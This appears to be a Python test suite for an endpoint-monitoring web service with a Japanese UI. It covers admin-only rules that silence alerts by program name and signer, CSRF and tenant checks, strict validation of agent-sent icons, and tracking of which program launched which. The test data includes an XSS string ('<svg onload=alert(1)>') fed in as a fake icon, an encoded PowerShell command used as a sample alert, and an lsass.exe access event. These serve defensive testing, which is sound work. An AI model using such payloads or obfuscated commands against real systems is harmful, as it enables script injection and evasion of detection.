        f["Signer"] = signer
    if psigner:
        f["ParentSigner"] = psigner
    return f
def newest_alert(agent_id=None):
    with SessionLocal() as s:
        q = s.query(Alert)
        if agent_id:
            q = q.filter(Alert.agent_id == agent_id)
        a = q.order_by(Alert.id.desc()).first()
        return a.id, a.status, a.resolution, a.quiet_id
def n_open_a():
    with SessionLocal() as s:
        return s.query(Alert).filter(Alert.tenant_id == a_tid, Alert.status == "open").count()
w = qt.who(by_claude())
check((w.actor_name, w.actor_signer, w.starter_name, w.starter_signer, w.has_starter, w.known)
      == ("pwsh.exe", "Microsoft Corporation", "claude.exe", "Anthropic, PBC", True, True)
      and qt.who(by_claude(parent=CLAUDE2)).key == w.key and qt.who(by_claude(psigner="Somebody Else")).key != w.key,
      "a program is told apart by its file name and who signed it, not by its folder")
w2 = qt.who({"SourceImage": "C:\\Tools\\Scan.exe", "SourceSigner": "Acme Software K.K.", "TargetImage": "C:\\Windows\\System32\\lsass.exe"})
check((w2.actor_name, w2.actor_signer, w2.has_starter, w2.known) == ("scan.exe", "Acme Software K.K.", False, True)
      and not qt.who(by_claude(psigner="")).known and not qt.who(by_claude(signer="")).known and not qt.who(by_claude(parent="", psigner="")).known
      and not qt.who({}).known and not qt.who("x").known and not qt.who({"Image": 5, "Signer": ["x"]}).known,
      "...and one nobody signed, or whose starter is not known, is not known at all")
open_before = n_open_a()
ingest(key, qalert(**by_claude()), qalert(**by_claude(parent=CLAUDE2)))
qa_id = newest_alert()[0]
page = A.get(f"/alerts/{qa_id}").text
check(newest_alert()[1:] == ("open", "", None) and "今後も問題なしにする" in page and f'href="/alerts/{qa_id}/quiet"' in page
      and "「claude.exe」(Anthropic, PBC) が起動した「pwsh.exe」(Microsoft Corporation)" in page and "同じ動きが 2 回" in page,
      "a 確認 お知らせ offers 「今後も問題なしにする」, and says for which programs")
check(f'href="/alerts/{qa_id}/quiet"' not in V.get(f"/alerts/{qa_id}").text
      and "管理者だけ" in V.get(f"/alerts/{qa_id}/quiet").text
      and post(V, f"/alerts/{qa_id}/quiet", f"/alerts/{qa_id}", scope="all").status_code == 303
      and "見つかりません" in B.get(f"/alerts/{qa_id}/quiet").text
      and post(B, f"/alerts/{qa_id}/quiet", "/alerts", scope="all").status_code == 303
      and TestClient(app).post(f"/alerts/{qa_id}/quiet", data={"scope": "all"}, follow_redirects=False).headers["location"] == "/login",
      "only an administrator of that organization is offered it")
with SessionLocal() as s:
    check(s.query(Quiet).count() == 0, "...and nobody else can make one")
r = A.post(f"/alerts/{qa_id}/quiet", data={"scope": "all", "csrf": "nope"}, follow_redirects=False)
with SessionLocal() as s:
    check(r.status_code == 303 and s.query(Quiet).count() == 0, "not without the page's token")
conf = A.get(f"/alerts/{qa_id}/quiet").text
check("今後も問題なしにしますか" in conf and "pwsh.exe" in conf and "Anthropic, PBC" in conf and "claude.exe" in conf and "中身を隠した命令" in conf
      and 'name="scope" value="pc" checked' in conf and 'name="scope" value="all"' in conf and "取り消せます" in conf
      and "どちらも Windows に入っているアプリです" not in conf and not [w for w in JARGON if w in visible(conf)],
      "the step before: what will not be shown any more, for which programs, on which PCs, in plain words")
# the ones that must stay before a person
ingest(key, qalert(**by_claude(psigner="Somebody Else Ltd.")), qalert(**by_claude(psigner="")), qalert(**by_claude(signer="")),
       qalert(**by_claude(parent="", psigner="")), qalert(rule="ps_download", **by_claude()))
page = A.get(f"/alerts/{qa_id}").text
check("同じ動きが 6 回" in page and "5 通りのアプリ" in page and f'href="/alerts/{qa_id}/quiet"' in page and page.count("内容を確かめる") == 2
      and "「claude.exe」(Anthropic, PBC) が起動した「pwsh.exe」(Microsoft Corporation) <span class=\"muted\">· 2 回" in page
      and "「claude.exe」(Somebody Else Ltd.) が起動した「pwsh.exe」(Microsoft Corporation) <span class=\"muted\">· 1 回" in page
      and "起動した「claude.exe」に署名がないので、選べません" in page and "「pwsh.exe」に署名がないので、選べません" in page
      and "起動したアプリが分からなかったので、選べません" in page
      and page.index("Anthropic, PBC") < page.index("Somebody Else Ltd.") < page.index("選べません"),
      "an お知らせ with several programs in it: a line for each, how often, and which of them can be chosen (those first)")
r = post(A, f"/alerts/{qa_id}/quiet", f"/alerts/{qa_id}/quiet", scope="pc", note="開発で使う\nClaude")
with SessionLocal() as s:
    q1 = s.query(Quiet).one()
    filed = s.query(Alert).filter(Alert.quiet_id == q1.id).all()
    check(r.status_code == 303 and r.headers["location"] == "/alerts?show=quiet" and q1.agent_id == agent_ui_id and q1.tenant_id == a_tid
          and (q1.rule_id, q1.actor_name, q1.actor_signer, q1.starter_name, q1.starter_signer, q1.note)
          == ("ps_encoded", "pwsh.exe", "Microsoft Corporation", "claude.exe", "Anthropic, PBC", "開発で使うClaude")
          and len(filed) == 2 and all(a.status == "resolved" and a.resolution == "quiet" and a.resolved_at == q1.created_at for a in filed),
          "made: the open ones it covers are settled with it, whichever folder the program was in")
    q1_id = q1.id
check(n_open_a() == open_before + 5, "...and nothing else: another signer, no signer, no starter, another rule stay 対応待ち")
lst = A.get("/alerts?show=quiet").text
check("問題なしにしたもの" in lst and "claude.exe" in lst and "Anthropic, PBC" in lst and "2 件" in lst and f'action="/quiet/{q1_id}/revoke"' in lst
      and "開発で使うClaude" in lst and f'action="/quiet/{q1_id}/revoke"' not in V.get("/alerts?show=quiet").text
      and "claude.exe" not in B.get("/alerts?show=quiet").text and not [w for w in JARGON if w in visible(lst)],
      "the list of what was decided: which programs, where, how many it has taken, and a way back for an administrator")
open_now, nav_before = n_open_a(), A.get("/alerts").text
ingest(key, qalert(**by_claude(parent=CLAUDE2, CommandLine="pwsh -EncodedCommand ZABpAHIA")))
qb_id, st, res, under = newest_alert()
page = A.get(f"/alerts/{qb_id}").text
check((st, res, under) == ("resolved", "quiet", q1_id) and n_open_a() == open_now
      and "届いたときに問題なしとして記録しました" in page and "対応待ちに戻す" not in page and "3 件" in A.get("/alerts?show=quiet").text
      and f"/alerts/{qb_id}" not in A.get("/alerts").text and f"/alerts/{qb_id}" not in A.get("/alerts?show=done").text
      and f"/alerts/{qb_id}" not in A.get("/").text,
      "the next one arrives settled: stored, listed under 「問題なしにしたもの」, and not under 対応待ち, 対応済み or on the first page")
hist = A.get(PC + "/hist").text
check("「今後も問題なしにする」と決めたもの</a>が 3 件" in hist and f"/alerts/{qb_id}" not in hist, "the PC's own history says how many, and does not list them")
post(A, f"/alerts/{qb_id}/reopen", f"/alerts/{qb_id}")
check(newest_alert()[1:] == ("resolved", "quiet", q1_id), "what a standing decision settled is not put back one by one")
ingest(key, qalert(level="high", **by_claude()))
check(newest_alert()[1:] == ("open", "", None), "an alert of the 重要 kind is never settled this way, whatever was decided")
hi_id = newest_alert()[0]
check("今後も問題なしにする" not in A.get(f"/alerts/{hi_id}").text and "まとめて問題なしにはできません" in A.get(f"/alerts/{hi_id}/quiet", follow_redirects=True).text,
      "...and is not offered it")
db_set(Alert, (Alert.id == hi_id,), status="resolved", resolution="handled", resolved_at=utcnow())
# another PC of the same organization: "this PC only" does not reach it
tok2 = make_token(A)
key2 = TestClient(app).post("/api/v1/enroll", json={"token": tok2, "hostname": "WIN-Q2", "user": "高橋"}).json()["agent_key"]
ingest(key2, qalert(**by_claude()))
q2a_id, st, res, _ = newest_alert()
check((st, res) == ("open", ""), "「このパソコンだけ」 does not reach another PC")
check("同じ設定が、すでにあります" in A.post(f"/alerts/{qa_id}/quiet", data={"scope": "pc", "csrf": csrf(A, "/alerts")}, follow_redirects=True).text
      or "すでに「今後も問題なしにする」の設定で記録されています" in A.get(f"/alerts/{qa_id}/quiet", follow_redirects=True).text,
      "the same decision is not made twice")
r = post(A, f"/alerts/{q2a_id}/quiet", f"/alerts/{q2a_id}/quiet", scope="all")
with SessionLocal() as s:
    q_all = s.query(Quiet).filter(Quiet.agent_id.is_(None)).one()
    q_all_id = q_all.id
check(newest_alert()[1:] == ("resolved", "quiet", q_all_id) and "すべてのパソコン" in A.get("/alerts?show=quiet").text, "「すべてのパソコン」: made from one PC's お知らせ")
ingest(keyB, qalert(**by_claude()))
check(newest_alert()[1:] == ("open", "", None), "...of that organization: another organization's PC is not touched")
ingest(key, qalert(**by_claude()))
check(newest_alert()[3] == q1_id, "a PC's own decision comes before the one for all")
# no signer at all (a PC with an older sheepdog), and both programs Microsoft's
ingest(key, qalert(Image=PWSH, ParentImage=CLAUDE1, ParentProcessId="1"))
old_id = newest_alert()[0]
page = A.get(f"/alerts/{old_id}").text
check("1.0.2.13 より前に届いたもの" in page and f'href="/alerts/{old_id}/quiet"' not in page
      and "1.0.2.13 以降" in A.get(f"/alerts/{old_id}/quiet", follow_redirects=True).text
      and post(A, f"/alerts/{old_id}/quiet", f"/alerts/{old_id}", scope="pc").status_code == 303,
      "an お知らせ from before the PC said who signed: the page says why it cannot be used")
ingest(key, qalert(rule="proc_lolbin", **by_claude(parent="C:\\Windows\\System32\\cmd.exe", psigner="Microsoft Windows")))
ms_id = newest_alert()[0]
check("どちらも Windows に入っているアプリです" in A.get(f"/alerts/{ms_id}/quiet").text, "two programs that are on every PC: the step before says so")
with SessionLocal() as s:
    check(s.query(Quiet).count() == 2, "nothing was made on the way")
# taken back
r = post(V, f"/quiet/{q1_id}/revoke", "/alerts?show=quiet")
r2 = post(B, f"/quiet/{q1_id}/revoke", "/alerts?show=quiet")
with SessionLocal() as s:
    check(s.query(Quiet).count() == 2, "taking one back: an administrator of that organization only")
post(A, f"/quiet/{q1_id}/revoke", "/alerts?show=quiet")
post(A, f"/quiet/{q_all_id}/revoke", "/alerts?show=quiet")
with SessionLocal() as s:
    left = s.query(Alert).filter(Alert.tenant_id == a_tid, Alert.rule_id == "ps_encoded", Alert.status == "resolved", Alert.resolution == "benign").count()
    check(s.query(Quiet).count() == 0 and s.query(Alert).filter(Alert.quiet_id.isnot(None)).count() == 0 and left >= 5
          and s.query(Alert).filter(Alert.resolution == "quiet").count() == 0,
          "taken back: what it settled stays settled, as 「問題ない操作だった」")
check(f"/alerts/{qb_id}" in A.get("/alerts?show=done").text or "中身を隠した命令" in A.get("/alerts?show=done").text, "...and is listed under 対応済み")
ingest(key, qalert(**by_claude()))
check(newest_alert()[1:] == ("open", "", None), "the next one is before a person again")
with SessionLocal() as s:       # leave the lists as the checks below expect them
    s.query(Alert).filter(Alert.tenant_id.in_((a_tid, b_tid)), Alert.status == "open", Alert.rule_id.in_(("ps_encoded", "ps_download", "proc_lolbin"))).update(
        {Alert.status: "resolved", Alert.resolution: "handled", Alert.resolved_at: utcnow()}, synchronize_session=False)
    s.commit()

# --- the programs' pictures: asked of the PC by name while an administrator's page is open (app/icons.py) ---
import base64 as _b64  # noqa: E402
import struct as _struct  # noqa: E402
import zlib as _zlib  # noqa: E402
from app import icons as ic  # noqa: E402
from app.models import AppIcon  # noqa: E402
def ico(w=32, dot=(1, 2, 3, 255)):
    """An .ico as the agent writes it (src/fileicon.c): w x w, BGRA, rows from the bottom up; the bottom row is `dot`, the rest clear."""
    px = bytearray(w * w * 4)
    px[0:w * 4] = bytes(dot) * w
    mask = bytes(((w + 31) // 32) * 4 * w)
    head = _struct.pack("<HHH", 0, 1, 1) + _struct.pack("<BBBBHHII", w if w < 256 else 0, w if w < 256 else 0, 0, 0, 1, 32, 40 + len(px) + len(mask), 22)
    return head + _struct.pack("<IiiHHIIiiII", 40, w, w * 2, 1, 32, 0, 0, 0, 0, 0, 0) + bytes(px) + mask
def b64(raw):
    return _b64.b64encode(raw).decode()
def png_rows(png):
    assert png[:8] == b"\x89PNG\r\n\x1a\n"
    w, h, depth, kind = _struct.unpack(">IIBB", png[16:26])
    n = _struct.unpack(">I", png[33:37])[0]
    raw = _zlib.decompress(png[41:41 + n])
    return w, h, depth, kind, [raw[y * (w * 4 + 1) + 1:(y + 1) * (w * 4 + 1)] for y in range(h)]
check(ic.key_of("") == "cbf29ce484222325" and ic.key_of("a") == "af63dc4c8601ec8c" and ic.key_of("foobar") == "85944171f73967e8"
      and ic.key_of("C:\\A\\a.exe") != ic.key_of("C:\\a\\a.exe"), "a picture's name is made from the program's place the way the PC makes it")
check(ic.knows("1.0.2.13") and ic.knows("1.0.3.0") and ic.knows("2.0.0.0") and not ic.knows("1.0.2.12") and not ic.knows("") and not ic.knows("x") and not ic.knows("1.0.2"),
      "the first version that sends pictures is 1.0.2.13")
w_, h_, depth, kind, rws = png_rows(ic.png_of(ico()))
check((w_, h_, depth, kind) == (32, 32, 8, 6) and rws[31] == bytes((3, 2, 1, 255)) * 32 and rws[0] == bytes(32 * 4) and len(ico()) == 4286,
      "an .ico of the agent's making becomes a PNG made here: the right way up, the colours in a PNG's order")
good = ico()
check(ic.png_of(ico(16)) and ic.png_of(ico(48)) and ic.png_of(ico(64)) and not ic.png_of(ico(15)) and not ic.png_of(ico(65)) and not ic.png_of(ico(128))
      and not ic.png_of(good[:-1]) and not ic.png_of(good + b"\x00") and not ic.png_of(b"") and not ic.png_of(b"\x89PNG\r\n\x1a\n" + bytes(100))
      and not ic.png_of(good[:4] + b"\x02" + good[5:]) and not ic.png_of(good[:36] + b"\x18" + good[37:]) and not ic.png_of(good[:18] + b"\x17" + good[19:])
      and not ic.png_of(good[:38] + b"\x01" + good[39:]) and not ic.png_of("text"),
      "anything else is not a picture: another size, cut short, something after it, two pictures, packed, 24 bits")
check(ic.decode(b64(good)) == good and ic.decode("@@@@" * 20) is None and ic.decode(b64(good)[:-1]) is None and ic.decode("QUJD") is None
      and ic.decode("A" * (ic.B64_MAX + 4)) is None and ic.decode(5) is None, "base64 is read strictly, and not past the size of a picture")
def drain():
    for c in pending():
        agent.patch(f"/api/v1/commands/{c['id']}", headers=AUTH, json={"state": "done", "result": "x"})
def fresh_list(rows, stops=()):
    """A list of programs that just came from the PC."""
    drain()
    age_last_list(400)
    live(A)
    for c in pending():
        if c["args"] == "list":
            agent.post(f"/api/v1/commands/{c['id']}/data", headers=AUTH, json={"events": rows + [{"stops": list(stops)}]})
            agent.patch(f"/api/v1/commands/{c['id']}", headers=AUTH, json={"state": "done", "result": f"apps: sent {len(rows)}"})
        else:       # (a question about pictures of the list before this one: answered with nothing)
            agent.patch(f"/api/v1/commands/{c['id']}", headers=AUTH, json={"state": "done", "result": "x"})
def icon_cmds(state=None):
    with SessionLocal() as s:
        q = s.query(Command).filter(Command.agent_id == agent_ui_id, Command.kind == "apps", Command.args.like("icons %"))
        if state:
            q = q.filter(Command.state == state)
        return [(c.id, c.state, c.args) for c in q.order_by(Command.id)]
def age_icon_cmds(seconds):
    with SessionLocal() as s:
        for c in s.query(Command).filter(Command.agent_id == agent_ui_id, Command.kind == "apps", Command.args.like("icons %")):
            c.created_at = c.created_at - _dt.timedelta(seconds=seconds)
        s.commit()
LIST4 = ROWS[:4]
K = [ic.key_of(r["p"]) for r in LIST4]
agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.2.12"})
fresh_list(LIST4)
live(A)
check(icon_cmds() == [] and '<img class="pic"' not in A.get(APPS).text, "a PC with an older sheepdog is not asked for pictures")
agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.2.13"})
live(V)
check(icon_cmds() == [], "a page of somebody who only looks asks the PC for nothing")
live(A)
cmds = icon_cmds()
check(len(cmds) == 1 and cmds[0][1] == "pending" and set(cmds[0][2].split()[1:]) == set(K) and len(cmds[0][2]) <= 255,
      "an administrator's page that is open: the PC is asked for the pictures that are not here, by name")
live(A)
check(len(icon_cmds()) == 1, "one question at a time")
got = [c for c in pending() if c["args"].startswith("icons ")]
icid = got[0]["id"]
check(len(got) == 1 and agent.post(f"/api/v1/commands/{icid}/data", headers=AUTH_B, json={"events": []}).status_code == 404,
      "the question reaches that PC, and no other PC can answer it")
r = agent.post(f"/api/v1/commands/{icid}/data", headers=AUTH, json={"events": [
    {"k": K[0], "i": b64(good)}, {"k": K[1], "i": ""}, {"k": K[2], "i": b64(good[:-8])}, {"k": K[0], "i": b64(ico(16))},
    {"k": "0123456789abcdef", "i": b64(good)}, {"k": 5, "i": b64(good)}, "junk", {"k": K[3], "i": "<svg onload=alert(1)>"}]})
with SessionLocal() as s:
    rows_ = {r_.key: r_ for r_ in s.query(AppIcon).filter(AppIcon.agent_id == agent_ui_id)}
    check(r.status_code == 200 and r.json()["stored"] == 2 and set(rows_) == set(K)
          and rows_[K[0]].png[:8] == b"\x89PNG\r\n\x1a\n" and png_rows(rows_[K[0]].png)[0] == 32 and rows_[K[1]].png is None and rows_[K[1]].got_at is not None
          and rows_[K[2]].png is None and rows_[K[2]].got_at is None and rows_[K[3]].png is None and rows_[K[3]].got_at is None,
          "what comes back: a picture is kept as a PNG made here, 'it has none' is remembered, anything else is as if not sent, and only what was asked for")
agent.patch(f"/api/v1/commands/{icid}", headers=AUTH, json={"state": "done", "result": "apps: icons 4 of 4"})
check(icon_cmds() == [] and agent.post(f"/api/v1/commands/{icid}/data", headers=AUTH, json={"events": []}).status_code == 404,
      "an answered question about pictures is not kept")
html = A.get(APPS).text
src = f'{APPS}/icon/{K[0]}'
r = A.get(src)
check(f'<img class="pic" src="{src}" width="32" height="32" alt=""' in html and html.count('<img class="pic"') == 1 and '<svg class="ic pic" aria-hidden="true"><use href="#i-exe"></use></svg>' in apps_tab(A, "main") and 'id="i-exe"' in html
      and r.status_code == 200 and r.headers["content-type"] == "image/png" and r.content[:8] == b"\x89PNG\r\n\x1a\n"
      and "private" in r.headers["cache-control"] and r.headers["x-content-type-options"] == "nosniff",
      "the list shows the picture beside the program's name, from this server")
check(V.get(src).status_code == 200 and B.get(src).status_code == 404 and A.get(f"{APPS}/icon/{K[1]}").status_code == 404
      and A.get(f"{APPS}/icon/nope").status_code == 404 and A.get(f"{APPS}/icon/{'0' * 16}").status_code == 404
      and TestClient(app).get(src, follow_redirects=False).status_code == 303,
      "a picture is for the people of that organization who are signed in")
# the programs that are stopped have their pictures too: the ones that came while they were on the PC's list
fresh_list(LIST4, [{"i": "cccccccccccccc0a", "p": LIST4[0]["p"], "a": 1, "n": 0, "l": 0}, {"i": "cccccccccccccc0b", "p": "C:\\Tools\\never-listed.exe", "a": 2, "n": 0, "l": 0}])
stopped = apps_tab(A, "stops")
check(stopped.count('<span class="swho"><img class="pic" src="' + src + '" width="32" height="32" alt=""') == 1
      and stopped.count('<span class="swho"><svg class="ic pic" aria-hidden="true"><use href="#i-exe"></use></svg>') == 1 and "never-listed.exe" in stopped,
      "the list of what is stopped shows each program's picture, or the plain mark where none has come")
fresh_list(LIST4)
j = live(A).json()
check('<img class="pic"' in j.get("html", "") or '<img class="pic"' in A.get(APPS).text, "the piece of the page a live list brings has the pictures too")
cmds = icon_cmds()
check(len(cmds) == 1 and set(cmds[0][2].split()[1:]) == {K[2], K[3]}, "asked again: only for what did not come")
def icon_row(k):
    with SessionLocal() as s:
        r_ = s.query(AppIcon).filter(AppIcon.agent_id == agent_ui_id, AppIcon.key == k).one()
        return r_.tries, r_.asked_at
for _ in range(ic.TRIES + 1):
    age_icon_cmds(200)
    live(A)
tired = icon_row(K[2])
age_icon_cmds(200)
live(A)
check(tired[0] == ic.TRIES and icon_row(K[2]) == tired and len(icon_cmds()) <= 1,
      "a picture that does not come (nobody is signed in at that PC) is asked for a few times, then left alone; old questions do not pile up")
with SessionLocal() as s:
    for r_ in s.query(AppIcon).filter(AppIcon.agent_id == agent_ui_id, AppIcon.got_at.is_(None)):
        r_.asked_at = r_.asked_at - ic.REST
    s.commit()
live(A)
cmds = icon_cmds()
check(len(cmds) == 1 and set(cmds[0][2].split()[1:]) == {K[2], K[3]}, "...and an hour later it is asked for again")
with SessionLocal() as s:
    r_ = s.query(AppIcon).filter(AppIcon.agent_id == agent_ui_id, AppIcon.key == K[1]).one()
    now_ = dt.datetime.utcnow()
    before_ = ic.wanted(s, r_.tenant_id, agent_ui_id, [K[1]], now_)
    r_.got_at = now_ - ic.NONE_AGAIN
    after_ = ic.wanted(s, r_.tenant_id, agent_ui_id, [K[1]], now_)
    s.rollback()
check(before_ == [] and after_ == [K[1]] and ic.NONE_AGAIN <= dt.timedelta(hours=1),
      "a program the PC said has no picture is asked about again an hour later (a PC that could not look just then says the same)")
age_icon_cmds(601)
check([c for c in pending() if c["args"].startswith("icons ")] == [] and icon_cmds()[0][1] == "canceled",
      "a question about pictures nobody fetched for ten minutes is not handed to the PC")
many = [{"s": 2, "k": 0, "c": 1, "t": NOW_S, "f": NOW_S - 90 * 86400, "b": 1, "x": 0, "p": f"C:\\Many\\app{i}.exe", "n": f"App {i}", "o": "Acme Software K.K."} for i in range(80)]
fresh_list(many)
live(A)
cmds = icon_cmds("pending")
asked_keys = [k for c in cmds for k in c[2].split()[1:]]
check(len(cmds) == ic.COMMANDS_AT_ONCE and all(len(c[2]) <= 255 and len(c[2].split()) - 1 <= ic.PER_COMMAND for c in cmds)
      and len(set(asked_keys)) == ic.COMMANDS_AT_ONCE * ic.PER_COMMAND and set(asked_keys) <= {ic.key_of(r["p"]) for r in many},
      "a long list: a few questions at a time, each short enough for its column")
steps = A.get(PC + "/settings").text
check("icons" not in shown(steps), "the list of steps on the PC's page is not filled with the questions about pictures")
drain()
check(icon_cmds() == [], "answered, they are gone")

# --- which program started which, and 「この起動元のものは、確かめたいものに出さない」 (app/launchers.py) ---
from app import launchers as ln  # noqa: E402
from app.models import Launcher  # noqa: E402
P_CL = "C:\\Users\\a\\AppData\\Local\\AnthropicClaude\\app-1.0\\claude.exe"
P_CL2 = "C:\\Users\\a\\AppData\\Local\\AnthropicClaude\\app-2.0\\claude.exe"
P_BASH, P_AWK = "C:\\Program Files\\Git\\usr\\bin\\bash.exe", "C:\\Program Files\\Git\\usr\\bin\\awk.exe"
P_CMD, P_NODE = "C:\\Windows\\System32\\cmd.exe", "C:\\Program Files\\nodejs\\node.exe"
P_DL, P_TMP = "C:\\Users\\a\\Downloads\\tool.exe", "C:\\Users\\a\\AppData\\Local\\Temp\\x.exe"
def prog(p, n="", o="", s=2, k=0, y=(), new=False):
    return {"s": s, "k": k, "c": 1, "t": NOW_S - 300, "f": NOW_S - (3600 if new else 90 * 86400), "b": 0 if new else 1, "x": 0, "p": p, "n": n, "o": o,
            "y": [ic.key_of(q) for q in y]}
def started(claude=P_CL, signer="Anthropic, PBC"):
    return [prog(claude, "Claude", signer),
            prog(P_BASH, s=1, y=[claude]),                                           # Claude -> bash
            prog(P_AWK, s=1, y=[P_BASH]),                                            # Claude -> bash -> awk
            prog(P_CMD, "Windows コマンド プロセッサ", "Microsoft Windows", k=2, y=[claude]),
            prog(P_NODE, "Node.js", "OpenJS Foundation", y=[P_CMD], new=True),       # Claude -> cmd -> node, new on this PC
            prog(P_DL, s=1, y=[claude]),                                             # ...in the person's own folders: stays
            prog(P_TMP, s=1, y=[P_BASH, claude])]
def n_look(html):
    return tab_n(html, "確かめたいもの")
def under_name(html):
    """Does the page list rows under a named program's name ("Claude から起動したもの (3)")?"""
    return bool(re.search(r"から起動したもの \(\d+\)", html))
NAMED = "出さない起動元 ("       # the line under the list that leads to the programs the contact named
got_rows, _ = ap.clean([{"p": "C:\\a\\a.exe", "y": [K[0], K[0], "nope", 5, None, K[1], K[2], K[3]]}, {"p": "C:\\a\\b.exe", "y": "x"}, {"p": "C:\\a\\c.exe"}])
check(got_rows[0]["y"] == [K[0], K[1], K[2]] and got_rows[1]["y"] == [] and got_rows[2]["y"] == [],
      "what started a program: only keys of pictures are kept, each once, three at most")
es = {e.path: e for e in ap.entries(ap.clean(started())[0], [], dt.datetime.utcnow())}
check([w.path for w in es[P_BASH].by] == [P_CL] and es[P_BASH].line == "" and [w.path for w in es[P_TMP].by] == [P_BASH, P_CL]
      and es[P_AWK].line == "Claude → bash.exe → awk.exe" and es[P_NODE].line == "Claude → Windows コマンド プロセッサ → Node.js" and es[P_CL].by == [],
      "a row names the rows that started it, and the line of them three steps up")
loop = {e.path: e for e in ap.entries(ap.clean([prog("C:\\a\\a.exe", y=["C:\\a\\b.exe", "C:\\a\\a.exe"]), prog("C:\\a\\b.exe", y=["C:\\a\\a.exe", "C:\\gone.exe"])])[0], [], dt.datetime.utcnow())}
check([w.path for w in loop["C:\\a\\a.exe"].by] == ["C:\\a\\b.exe"] and loop["C:\\a\\a.exe"].line == "",
      "no row started itself, a program that is not on the list is not named, and two that name each other make no line")
# a part of Windows that only hands a start over (「アプリの選択」, the desktop) is not named as what started a program
P_OW, P_EX, P_VS, P_HUB, P_PW = ("C:\\Windows\\System32\\OpenWith.exe", "C:\\Windows\\explorer.exe", "C:\\Program Files\\VS\\devenv.exe",
                                 "C:\\Program Files\\VS\\ServiceHub.exe", "C:\\Program Files\\VS\\PerfWatson2.exe")
def handed(ow_by=(P_EX,), ow=P_OW, ow_k=2):
    rows = [prog(P_EX, "エクスプローラー", "Microsoft Windows", k=2), prog(ow, "アプリの選択", "Microsoft Windows", k=ow_k, y=ow_by),
            prog(P_VS, "Visual Studio", "Microsoft Corporation", k=1, y=[ow]), prog(P_HUB, "ServiceHub", "Microsoft Corporation", k=1, y=[P_VS]),
            prog(P_PW, "PerfWatson2", "Microsoft Corporation", k=1, y=[P_VS]), prog(P_CL, "Claude", "Anthropic, PBC")]
    return {e.path: e for e in ap.entries(ap.clean(rows)[0], [], dt.datetime.utcnow())}
ho = handed()
check(ho[P_VS].by == [] and ho[P_VS].root is None and ho[P_HUB].root is ho[P_VS] and ho[P_PW].line == ""
      and [f.root.title for f in ap.started_together(list(ho.values())) if isinstance(f, ap.Fold)] == ["Visual Studio"],
      "the program somebody chose in 「アプリの選択」 stands by itself, and what it started is under ITS name")
check([w.path for w in handed(ow_by=(P_CL,))[P_VS].by] == [P_CL] and handed(ow_by=(P_CL,))[P_PW].line == "Claude → Visual Studio → PerfWatson2",
      "...opened from another program through it: that program is what started it")
check([w.path for w in handed(ow="C:\\Users\\a\\Downloads\\OpenWith.exe", ow_k=0)[P_VS].by] == ["C:\\Users\\a\\Downloads\\OpenWith.exe"],
      "...only the real part of Windows is passed over: a file that merely has its name is named")
check(handed(ow_by=(P_OW, P_VS))[P_VS].by == [], "...and parts that name each other do not go round for ever")
check(ln.admin_only(P_BASH) and ln.admin_only("c:\\windows\\system32\\cmd.exe") and ln.admin_only("C:\\Program Files (x86)\\a\\a.exe")
      and not ln.admin_only(P_DL) and not ln.admin_only(P_CL) and not ln.admin_only("C:\\ProgramData\\a.exe") and not ln.admin_only("D:\\Program Files\\a.exe")
      and not ln.admin_only("C:\\Program Files Evil\\a.exe") and not ln.admin_only(""),
      "where only an administrator can put a file: Program Files and Windows on the system drive, nothing else")
check(ln.can_name(es[P_CL]) and not ln.can_name(es[P_CMD]) and not ln.can_name(es[P_BASH]) and not ln.can_name(es[P_DL]),
      "a program can be named as a starter when it is signed and not a part of Windows")
fresh_list(started())
html = A.get(APPS).text
main = apps_tab(A, "main")
check(n_look(html) == 5 and NAMED not in html and not under_name(apps_tab(A, "named"))
      and html.count('<span class="fr">') == 5 and '<span class="fr">Claude から起動</span>' in html and '<span class="fr">bash.exe ほか 1 から起動</span>' in html
      and "たどると: Claude → bash.exe → awk.exe" in html and not [w for w in JARGON if w in html],
      "a row says which program started it, in words after who made it; the line of them when the row is opened")
es5 = [e for e in ap.entries(ap.clean(started())[0], [], dt.datetime.utcnow()) if e.count and e.look and not e.windows]
folds = ap.started_together(es5)
check(len(folds) == 1 and isinstance(folds[0], ap.Fold) and folds[0].root.path == P_CL and len(folds[0].rows) == 5 and folds[0].unk == 4
      and folds[0].note == "うち 4 種類は発行元が分かりません" and es[P_NODE].root.path == P_CL and es[P_CL].root is None,
      "the rows that go back to the same program - through bash, through cmd - stand under its name")
lone = {e.path: e for e in ap.entries(ap.clean([prog(P_CL, "Claude", "Anthropic, PBC"), prog(P_BASH, s=1, y=[P_CL]), prog(P_DL, s=1), prog(P_NODE, "Node.js", "OpenJS Foundation", new=True)])[0], [], dt.datetime.utcnow())}
laid = ap.started_together([lone[P_BASH], lone[P_DL], lone[P_NODE]])
check([type(x).__name__ for x in laid] == ["Entry"] * 3 and ap.started_together([]) == [],
      "one row of a program, or a row nothing started, stands alone: two or more make a fold")
check(html.count('<details class="grp"') == 1 and "<b>Claude</b><span>から起動したもの</span>" in html and '<span class="gc">5 種類</span>' in html
      and "うち 4 種類は発行元が分かりません" in html and html.count('<details class="prog') == 5 and '<details class="grp"' not in main
      and main.count('<details class="prog') == tab_n(html, "動いているもの") == 6,
      "among what deserves a look, what one program started is one line to open - nothing left out, the number at the list counts every row; the list of all that runs is flat")
ask = f'action="{APPS}/from/ask"'
gone = "確かめたいものに出さない</button>"
check(html.count(ask) == 1 and "「Claude」から起動したものを、" + gone in html and "「Windows コマンド プロセッサ」から" not in html + main and "「bash.exe」から" not in html + main
      and main.count(ask) == 5 and ask not in apps_all(V),
      "an administrator is offered to keep what a signed program started off the first list - not a part of Windows, not an unsigned one; once on the fold, not again in its rows; a viewer is offered nothing")
r = post(A, f"{APPS}/from/ask", APPS, key=ap.key_of(P_CL))
check(r.status_code == 200 and "「Claude」から起動したものを、「確かめたいもの」に出さないようにしますか?" in r.text and "Anthropic, PBC" in r.text and "いま 3 件が外れます" in r.text
      and "Program Files と Windows のフォルダ" in r.text and f'action="{APPS}/from"' in r.text and not [w for w in JARGON if w in r.text],
      "before it is set: which program, how many rows move now, and that what is in a person's own folders stays")
for bad_key in (ap.key_of(P_CMD), ap.key_of(P_BASH), "nope", ""):
    r = post(A, f"{APPS}/from", APPS, key=bad_key)
    check(r.status_code == 303, f"a program that cannot be named is refused ({bad_key or 'nothing'})")
r = post(V, f"{APPS}/from", APPS, key=ap.key_of(P_CL))
with SessionLocal() as s:
    check(r.status_code in (303, 403) and s.query(Launcher).count() == 0, "nothing was set by those, nor by somebody who only looks")
